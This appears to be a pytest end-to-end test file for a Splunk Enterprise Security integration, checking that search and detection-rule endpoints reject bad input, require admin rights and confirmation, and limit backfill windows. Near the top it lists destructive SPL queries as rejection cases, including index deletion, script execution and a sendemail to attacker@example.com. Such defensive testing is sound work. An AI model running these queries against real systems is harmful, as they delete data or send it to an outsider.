"""Tier 2 boundary & rejection E2E tests for Splunk ES Findings, Closeout & ES Detections (Area 4)."""

from __future__ import annotations

from typing import Any

import pytest

from tests.e2e_v28.conftest import V28ClientBundle
from tests.e2e_v28.mocks import MockSplunkHTTPServer, exchange_web_auth

pytestmark = [pytest.mark.e2e, pytest.mark.tier2]

_DESTRUCTIVE_SPL_CASES = (
    "| delete",
    "| script python evil",
    "| outputlookup evil.csv",
    "search index=_internal | delete",
    "index=main | sendemail to=attacker@example.com",
)


@pytest.mark.feature("F12")
@pytest.mark.feature("F21")
@pytest.mark.parametrize("bad_spl", _DESTRUCTIVE_SPL_CASES)
def test_destructive_spl_rejected_in_splunk_search_and_es_detections(
    authed_admin_client: V28ClientBundle,
    bad_spl: str,
) -> None:
    """Destructive SPL commands are rejected 400 in both /api/splunk/search and /api/admin/es-detections."""
    sp_mock: MockSplunkHTTPServer = authed_admin_client.mocks["splunk"]

    search_resp = authed_admin_client.client.post(
        "/api/splunk/search",
        json={"spl": bad_spl},
        headers=authed_admin_client.headers,
    )
    assert search_resp.status_code == 400
    search_body = search_resp.json()
    assert search_body["ok"] is False
    assert search_body.get("blocked") is True

    update_resp = authed_admin_client.client.post(
        "/api/admin/es-detections",
        json={
            "action": "update",
            "name": "Access - Brute Force Attempts - Rule",
            "fields": {"search": bad_spl},
            "double_confirmed": True,
        },
        headers=authed_admin_client.headers,
    )
    clone_resp = authed_admin_client.client.post(
        "/api/admin/es-detections",
        json={
            "action": "clone_version",
            "name": "Access - Brute Force Attempts - Rule",
            "new_version_label": "v2-bad",
            "overrides": {"search": bad_spl},
            "double_confirmed": True,
        },
        headers=authed_admin_client.headers,
    )
    for action_label, det_resp in (("update", update_resp), ("clone_version", clone_resp)):
        assert det_resp.status_code == 400
        det_body = det_resp.json()
        assert det_body["ok"] is False
        err_low = str(det_body.get("error") or "").lower()
        assert "unknown" not in err_low, (
            f"Unknown-action fallback leaked for {action_label}: {err_low}"
        )
        assert "unsupported" not in err_low, (
            f"Unsupported-action fallback leaked for {action_label}: {err_low}"
        )
        assert any(
            tok in err_low
            for tok in (
                "spl",
                "command",
                "delete",
                "script",
                "outputlookup",
                "blocked",
                "permitted",
                "readonly",
                "read-only",
                "destructive",
            )
        ), f"Expected destructive-SPL validation error for {action_label}, got: {err_low}"

    # Zero search jobs or saved/searches writes may occur
    assert sp_mock.requests_for("/services/search/jobs", method="POST") == []
    assert [
        r
        for r in sp_mock.requests_for("/servicesNS/")
        if r["method"] in ("POST", "PUT")
        and ("saved/searches" in r["path"] or "search/jobs" in r["path"])
    ] == []


@pytest.mark.feature("F21")
@pytest.mark.parametrize(
    ("earliest_time", "latest_time"),
    [
        ("-8d", "now"),
        ("-169h", "now"),
        ("-1mon", "now"),
        ("-1h", "-2h"),
    ],
)
def test_es_detections_backfill_rejects_window_over_7_days_and_inverted_bounds(
    authed_admin_client: V28ClientBundle,
    earliest_time: str,
    latest_time: str,
) -> None:
    """dispatch_backfill rejects >7-day windows, month snaps, and latest <= earliest with 400."""
    sp_mock: MockSplunkHTTPServer = authed_admin_client.mocks["splunk"]

    resp = authed_admin_client.client.post(
        "/api/admin/es-detections",
        json={
            "action": "dispatch_backfill",
            "name": "Access - Brute Force Attempts - Rule",
            "earliest_time": earliest_time,
            "latest_time": latest_time,
            "double_confirmed": True,
        },
        headers=authed_admin_client.headers,
    )
    assert resp.status_code == 400
    body = resp.json()
    assert body["ok"] is False
    err_low = str(body.get("error") or "").lower()
    assert "unknown" not in err_low, f"Unknown-action fallback leaked: {err_low}"
    assert "unsupported" not in err_low, f"Unsupported-action fallback leaked: {err_low}"
    assert any(
        tok in err_low for tok in ("7", "day", "window", "earliest", "latest", "backfill")
    ), f"Expected backfill window/bounds validation error, got: {err_low}"

    dispatch_reqs = [
        r
        for r in sp_mock.requests_for("/servicesNS/")
        if r["path"].endswith("/dispatch")
    ]
    assert dispatch_reqs == []


@pytest.mark.feature("F21")
def test_es_detections_high_impact_actions_require_double_confirmed(
    authed_admin_client: V28ClientBundle,
) -> None:
    """set_mode -> On/Off and dispatch_backfill require double_confirmed=True."""
    sp_mock: MockSplunkHTTPServer = authed_admin_client.mocks["splunk"]

    for payload in (
        {"action": "set_mode", "name": "Access - Brute Force Attempts - Rule", "mode": "On"},
        {"action": "set_mode", "name": "Access - Brute Force Attempts - Rule", "mode": "Off", "double_confirmed": False},
        {
            "action": "dispatch_backfill",
            "name": "Access - Brute Force Attempts - Rule",
            "earliest_time": "-24h",
            "latest_time": "now",
        },
    ):
        resp = authed_admin_client.client.post(
            "/api/admin/es-detections",
            json=payload,
            headers=authed_admin_client.headers,
        )
        assert resp.status_code == 400
        assert resp.json()["ok"] is False

    saved_search_writes = [
        r
        for r in sp_mock.requests_for("/servicesNS/")
        if r["method"] in ("POST", "PUT") and "saved/searches" in r["path"]
    ]
    assert saved_search_writes == []


@pytest.mark.feature("F21")
def test_es_detections_never_issue_put_to_saved_searches(
    authed_admin_client: V28ClientBundle,
) -> None:
    """All saved/searches mutations (set_mode, update, clone_version) must use POST and never PUT."""
    sp_mock: MockSplunkHTTPServer = authed_admin_client.mocks["splunk"]
    det_name = "Access - Brute Force Attempts - Rule"

    mode_test = authed_admin_client.client.post(
        "/api/admin/es-detections",
        json={"action": "set_mode", "name": det_name, "mode": "Testing", "double_confirmed": True},
        headers=authed_admin_client.headers,
    )
    assert mode_test.status_code == 200
    assert mode_test.json()["ok"] is True

    upd = authed_admin_client.client.post(
        "/api/admin/es-detections",
        json={
            "action": "update",
            "name": det_name,
            "fields": {"description": "Updated description via POST"},
            "double_confirmed": True,
        },
        headers=authed_admin_client.headers,
    )
    assert upd.status_code == 200
    assert upd.json()["ok"] is True

    cloned = authed_admin_client.client.post(
        "/api/admin/es-detections",
        json={
            "action": "clone_version",
            "name": det_name,
            "new_version_label": "v2",
            "overrides": {"description": "Cloned v2"},
            "double_confirmed": True,
        },
        headers=authed_admin_client.headers,
    )
    assert cloned.status_code == 200
    assert cloned.json()["ok"] is True

    put_requests = [
        r
        for r in sp_mock.requests_for("/servicesNS/")
        if r["method"] == "PUT" and "saved/searches" in r["path"]
    ]
    assert put_requests == []

    post_requests = [
        r
        for r in sp_mock.requests_for("/servicesNS/")
        if r["method"] == "POST" and "saved/searches" in r["path"]
    ]
    assert len(post_requests) >= 3


@pytest.mark.feature("F9")
def test_splunk_es_correlation_toggle_rejects_blank_name(
    authed_admin_client: V28ClientBundle,
) -> None:
    """POST /api/splunk-es/correlation-toggle rejects empty or whitespace names with 400."""
    for blank_name in ("", "   \t\n "):
        resp = authed_admin_client.client.post(
            "/api/splunk-es/correlation-toggle",
            json={"name": blank_name, "enabled": False, "double_confirmed": True},
            headers=authed_admin_client.headers,
        )
        assert resp.status_code == 400
        assert resp.json()["ok"] is False

    assert authed_admin_client.mocks["splunk"].requests_log == []


@pytest.mark.feature("F8")
@pytest.mark.parametrize("fault_status", [403, 500])
def test_splunk_es_closing_schema_falls_back_gracefully_on_403_and_500(
    make_v28_client: Any,
    mock_splunk_http: MockSplunkHTTPServer,
    fault_status: int,
) -> None:
    """GET /api/splunk-es/closing-schema?refresh=1 falls back to NOTABLE_STATUS_MAP & MC_DISPOSITIONS."""
    client, _app, token = make_v28_client(wire_http_mocks=True, inject_real_clients=True)
    exchange_web_auth(client, token)

    mock_splunk_http.set_fault(
        "/servicesNS/-/-/configs/conf-incident_review",
        fault_status,
        body={"messages": [{"type": "ERROR", "text": f"Simulated HTTP {fault_status}"}]},
    )

    resp = client.get("/api/splunk-es/closing-schema", params={"refresh": "1"})
    assert resp.status_code == 200
    body = resp.json()
    assert body["ok"] is True

    schema = body if "statuses" in body else body.get("schema", {})
    assert schema["source"] == "fallback"

    status_codes = {s["code"] for s in schema["statuses"]}
    assert {1, 2, 3, 4, 5} <= status_codes

    disp_ids = {d["id"] for d in schema["dispositions"]}
    assert {f"disposition:{i}" for i in range(1, 7)} <= disp_ids


@pytest.mark.feature("F21")
def test_es_detections_endpoint_requires_admin_flag(
    authed_v28_client: V28ClientBundle,
) -> None:
    """GET and POST /api/admin/es-detections return 403 when admin_enabled=False."""
    get_resp = authed_v28_client.client.get("/api/admin/es-detections")
    assert get_resp.status_code == 403
    assert get_resp.json()["ok"] is False

    post_resp = authed_v28_client.client.post(
        "/api/admin/es-detections",
        json={"action": "set_mode", "name": "Access - Brute Force Attempts - Rule", "mode": "Testing"},
        headers=authed_v28_client.headers,
    )
    assert post_resp.status_code == 403
    assert post_resp.json()["ok"] is False
    assert authed_v28_client.mocks["splunk"].requests_log == []


@pytest.mark.feature("F9")
def test_splunk_es_action_rejects_missing_record_ids_or_mutation_fields(
    authed_v28_client: V28ClientBundle,
) -> None:
    """POST /api/splunk-es/action rejects missing/empty record_ids or missing status/update fields with 400."""
    sp_mock: MockSplunkHTTPServer = authed_v28_client.mocks["splunk"]

    missing_ids_payloads = (
        {"status": "4", "double_confirmed": True},
        {"record_ids": [], "status": "4", "double_confirmed": True},
        {"record_ids": ["", "   "], "status": "4", "double_confirmed": True},
    )
    for payload in missing_ids_payloads:
        resp = authed_v28_client.client.post(
            "/api/splunk-es/action",
            json=payload,
            headers=authed_v28_client.headers,
        )
        assert resp.status_code == 400
        body = resp.json()
        assert body["ok"] is False
        err_low = str(body.get("error") or "").lower()
        assert "unknown" not in err_low
        assert "unsupported" not in err_low
        assert "id" in err_low, f"Expected record_ids validation error, got: {err_low}"

    missing_status_resp = authed_v28_client.client.post(
        "/api/splunk-es/action",
        json={"record_ids": ["es-fnd-001@@notable@@1001"], "double_confirmed": True},
        headers=authed_v28_client.headers,
    )
    assert missing_status_resp.status_code == 400
    missing_status_body = missing_status_resp.json()
    assert missing_status_body["ok"] is False
    status_err_low = str(missing_status_body.get("error") or "").lower()
    assert "unknown" not in status_err_low
    assert "unsupported" not in status_err_low
    assert any(
        tok in status_err_low for tok in ("status", "field", "update", "note", "mutation")
    ), f"Expected status/update-field validation error, got: {status_err_low}"

    assert sp_mock.requests_log == []
